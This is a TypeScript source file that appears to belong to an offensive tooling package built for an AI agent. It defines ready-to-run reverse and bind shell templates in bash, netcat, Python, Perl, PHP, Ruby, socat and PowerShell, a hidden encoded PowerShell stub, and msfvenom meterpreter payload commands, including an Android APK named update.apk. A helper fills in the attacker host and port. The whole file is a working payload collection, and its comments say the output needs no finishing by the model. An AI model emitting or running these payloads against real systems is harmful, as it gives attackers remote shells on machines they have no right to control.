/**
 * Payload templates: reverse and bind shells per language, and the privilege and
 * delivery snippets an engagement reaches for repeatedly.
 *
 * Templates carry `{lhost}`, `{lport}`, and `{target}` placeholders that the tool
 * substitutes from the caller's arguments, so an emitted payload is ready to run
 * rather than a fragment the model has to finish.
 * @module @deepseek-ai/dsh-tool-hacking/native/payloads
 */

/** A payload template. */
export interface PayloadTemplate {
  /** Stable identifier the caller names. */
  readonly id: string
  /** Language or mechanism the payload runs in. */
  readonly language: string
  /** One line naming what it does and where it runs. */
  readonly description: string
  /** Template body with `{lhost}`/`{lport}`/`{target}` placeholders. */
  readonly template: string
}

/** Reverse-shell templates by language and platform. */
export const PAYLOADS: readonly PayloadTemplate[] = [
  { id: 'bash-tcp', language: 'bash', description: 'Bash /dev/tcp reverse shell; no dependencies.', template: 'bash -i >& /dev/tcp/{lhost}/{lport} 0>&1' },
  { id: 'bash-nc', language: 'bash', description: 'Netcat reverse shell with a named pipe.', template: 'rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc {lhost} {lport} > /tmp/f' },
  { id: 'sh-udp', language: 'sh', description: 'UDP reverse shell for TCP-filtered hosts.', template: 'sh -i >& /dev/udp/{lhost}/{lport} 0>&1' },
  { id: 'python3', language: 'python', description: 'Python 3 pty reverse shell.', template: 'python3 -c \'import socket,os,pty;s=socket.socket();s.connect(("{lhost}",{lport}));[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn("/bin/bash")\'' },
  { id: 'perl', language: 'perl', description: 'Perl reverse shell.', template: 'perl -e \'use Socket;$i="{lhost}";$p={lport};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){{open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");}}\'' },
  { id: 'php-exec', language: 'php', description: 'PHP reverse shell through an existing execution primitive.', template: 'php -r \'$sock=fsockopen("{lhost}",{lport});exec("/bin/sh -i <&3 >&3 2>&3");\'' },
  { id: 'ruby', language: 'ruby', description: 'Ruby reverse shell.', template: 'ruby -rsocket -e \'f=TCPSocket.open("{lhost}",{lport}).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)\'' },
  { id: 'socat', language: 'shell', description: 'Socat pty reverse shell; upgrades a dumb shell immediately.', template: 'socat TCP:{lhost}:{lport} EXEC:"bash -li",pty,stderr,sigint,setsid,sane' },
  { id: 'powershell', language: 'powershell', description: 'PowerShell TCP reverse shell for Windows.', template: '$c=New-Object Net.Sockets.TCPClient("{lhost}",{lport});$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+"PS "+(pwd).Path+"> ";$sb=([text.encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length);$s.Flush()};$c.Close()' },
  { id: 'powershell-enc', language: 'powershell', description: 'Base64 command stub; paste the -EncodedCommand value from payload_encode.', template: 'powershell -NoP -NonI -W Hidden -EncodedCommand {target}' },
  { id: 'msfvenom-android', language: 'shell', description: 'Android APK payload command for a rooted or side-loaded target.', template: 'msfvenom -p android/meterpreter/reverse_tcp LHOST={lhost} LPORT={lport} -o update.apk' },
  { id: 'msfvenom-win', language: 'shell', description: 'Windows x64 executable payload command.', template: 'msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST={lhost} LPORT={lport} -f exe -o payload.exe' },
  { id: 'msfvenom-elf', language: 'shell', description: 'Linux ELF payload command.', template: 'msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST={lhost} LPORT={lport} -f elf -o payload.elf' },
  { id: 'msfvenom-ps1', language: 'shell', description: 'PowerShell one-liner payload as base64 command.', template: 'msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST={lhost} LPORT={lport} -f psh-reflection -o p.ps1' },
  { id: 'nc-bind', language: 'shell', description: 'Bind shell on the target; connect back with netcat.', template: 'nc -lvnp {lport} -e /bin/bash' },
]

/**
 * Render one template with the caller's values. An unknown placeholder is left
 * verbatim so the emitted payload never silently loses a required value.
 *
 * @param template - template body.
 * @param values - replacement map.
 * @returns the rendered payload.
 */
export function renderTemplate(template: string, values: Readonly<Record<string, string>>): string {
  return template.replace(/\{(\w+)\}/gu, (whole, key: string) => values[key] ?? whole)
}
